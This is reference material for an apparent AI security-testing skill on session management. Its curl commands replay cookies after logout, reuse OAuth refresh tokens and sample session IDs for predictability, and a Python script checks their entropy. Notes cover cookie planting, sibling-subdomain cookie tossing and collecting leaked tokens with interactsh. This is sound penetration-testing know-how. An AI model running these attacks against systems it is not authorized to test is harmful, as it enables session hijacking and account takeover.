# session_management: sandbox tooling

Reference material for the `session_management` skill, moved out of SKILL.md unchanged.

## Tooling in the sandbox

```bash
# Two jars, replay stolen cookie after logout
curl -s -c victim.jar -d 'email=v@x&password=...' https://TARGET/login -o /dev/null
SID=$(awk '$6=="session"{print $7}' victim.jar)
curl -s -b victim.jar https://TARGET/logout -o /dev/null
curl -s -H "Cookie: session=$SID" https://TARGET/api/me -w '\n%{http_code}\n'   # 200 + data = not invalidated

# Refresh token reuse
curl -s -X POST https://TARGET/oauth/token -d "grant_type=refresh_token&refresh_token=$R1&client_id=..."   # first use -> R2
curl -s -X POST https://TARGET/oauth/token -d "grant_type=refresh_token&refresh_token=$R1&client_id=..."   # replay: should fail and revoke R2

# Predictability: sample IDs and look at them
for i in $(seq 1 30); do curl -sI https://TARGET/ | grep -i '^set-cookie: *sid' ; done | sort | head
```

```python
# Entropy / pattern check on collected IDs (python3)
import base64, collections, math
ids = open('ids.txt').read().split()
print(len(ids), set(len(i) for i in ids))
for i in ids[:5]:
    try: print(i, base64.urlsafe_b64decode(i + '=' * (-len(i) % 4)))
    except Exception: pass
H = lambda s: -sum(c/len(s)*math.log2(c/len(s)) for c in collections.Counter(s).values())
print([round(H(i), 2) for i in ids[:5]])
```

Browser (isolated jars): `browser_exec(session="attacker")` for the attacker jar and `session="victim"` for the victim; `js('document.cookie = "sid=KNOWN; path=/"')` plants a cookie in the **same-origin** jar. To prove sibling-subdomain tossing, first navigate that tab to the sibling host (a real subdomain you control or an XSS on it) and set `Domain=.target.com`. Cookies with `HttpOnly` cannot be read via JS: read them from the proxy history or the network panel instead. JWT sessions: `jwt_tool`/python decoders and the `authentication_jwt` skill. Use `interactsh-client` to detect Referer leakage and for collecting URL-borne tokens from images.

The PoC page for cookie-write attacks can be served locally (`python3 -m http.server 8088 -d /workspace/pocs`) from a **different registrable domain than the target**, which models a true attacker page; a sibling-subdomain primitive must come from an actual bug on a subdomain, not from your own host.
